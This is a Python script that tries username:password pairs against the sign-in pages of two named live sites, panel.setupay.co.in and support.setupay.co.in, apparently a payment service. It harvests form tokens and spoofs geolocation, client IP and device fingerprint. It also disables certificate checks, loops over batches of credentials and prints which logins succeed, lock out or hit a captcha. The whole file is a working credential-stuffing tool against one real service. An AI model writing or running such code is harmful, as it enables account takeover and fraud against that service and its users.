import requests,re,sys,json
requests.packages.urllib3.disable_warnings()
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
SIGN="https://panel.setupay.co.in/SignIn"
SUP="https://support.setupay.co.in/"

def sess():
    s=requests.Session()
    s.headers.update({"User-Agent":UA,"Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8","Accept-Language":"en-US,en;q=0.9"})
    return s

def fld(h,n):
    m=re.search("name=\""+re.escape(n)+"\"[^>]*?value=\"([^\"]*)\"",h)
    return m.group(1) if m else ""

def txt(h):
    h=re.sub(r"<script.*?</script>"," ",h,flags=re.S|re.I)
    h=re.sub(r"<style.*?</style>"," ",h,flags=re.S|re.I)
    t=re.sub(r"<[^>]+>"," ",h)
    t=re.sub(r"\s+"," ",t)
    return t.strip()

def sup(u,p):
    s=sess(); h=s.get(SUP,verify=False,timeout=25).text
    data={"__EVENTTARGET":"btnLogin","__EVENTARGUMENT":"","__VIEWSTATE":fld(h,"__VIEWSTATE"),"__VIEWSTATEGENERATOR":fld(h,"__VIEWSTATEGENERATOR"),"__EVENTVALIDATION":fld(h,"__EVENTVALIDATION"),"txtloginid":u,"txtpassword":p,"spRemember":"on","btnLogin":"Sign In","hdnLatitude":"28.6139","hdnLongitude":"77.2090","hdnAccuracy":"10","hdnGeoStatus":"granted","hdnDeviceInfo":UA,"hdnTimeZone":"Asia/Kolkata","hdnScreen":"1920x1080"}
    r=s.post(SUP,data=data,verify=False,timeout=25)
    body=txt(r.text)
    low=body.lower()
    flags=[k for k in ["invalid","incorrect","wrong","locked","attempt","captcha","location","welcome","dashboard","logout","sign out","otp","pin"] if k in low]
    print("SUPCHECK u="+u+" p="+p+" st="+str(r.status_code)+" len="+str(len(r.text))+" flags="+json.dumps(flags))
    if any(x in low for x in ["invalid","incorrect","wrong","locked","location"]):
        m=re.search(r"[^.]*(invalid|incorrect|wrong|locked|location)[^.]*\.",body,re.I)
        if m: print("  MSG="+m.group(0)[:200])
    else:
        print("  BODYT="+body[-400:])

def pan(u,p,mode="OTP"):
    s=sess(); h=s.get(SIGN,verify=False,timeout=25).text
    data={"__VIEWSTATE":fld(h,"__VIEWSTATE"),"__VIEWSTATEGENERATOR":fld(h,"__VIEWSTATEGENERATOR"),"UserID":u,"password":p,"loginMode":mode,"htypes":"","hClientIp":"103.171.45.179","hDeviceFingerprint":"fp-9f2a1c","hLatitude":"28.6139","hLongitude":"77.2090","hGeoAccuracy":"10","hGeoReq":"1"}
    r=s.post(SIGN,data=data,verify=False,timeout=25)
    body=txt(r.text)
    low=body.lower()
    flags=[k for k in ["invalid","incorrect","wrong","locked","attempt","captcha","location","welcome","dashboard","otp","pin","send otp"] if k in low]
    print("PANCHECK u="+u+" p="+p+" st="+str(r.status_code)+" len="+str(len(r.text))+" flags="+json.dumps(flags))
    if any(x in low for x in ["invalid","incorrect","wrong","locked","captcha","location"]):
        m=re.search(r"[^.]*(invalid|incorrect|wrong|locked|captcha|location)[^.]*\.",body,re.I)
        if m: print("  MSG="+m.group(0)[:200])
    else:
        print("  BODYT="+body[-400:])

if __name__=="__main__":
    a=sys.argv[1]
    if a=="supcheck":
        ps=sys.argv[2:]
        for x in ps:
            u,p=x.split(":",1); sup(u,p)
    elif a=="pancheck":
        ps=sys.argv[2:]
        for x in ps:
            u,p=x.split(":",1); pan(u,p)
    elif a=="pan1": pan(sys.argv[2],sys.argv[3])
    elif a=="sup1": sup(sys.argv[2],sys.argv[3])
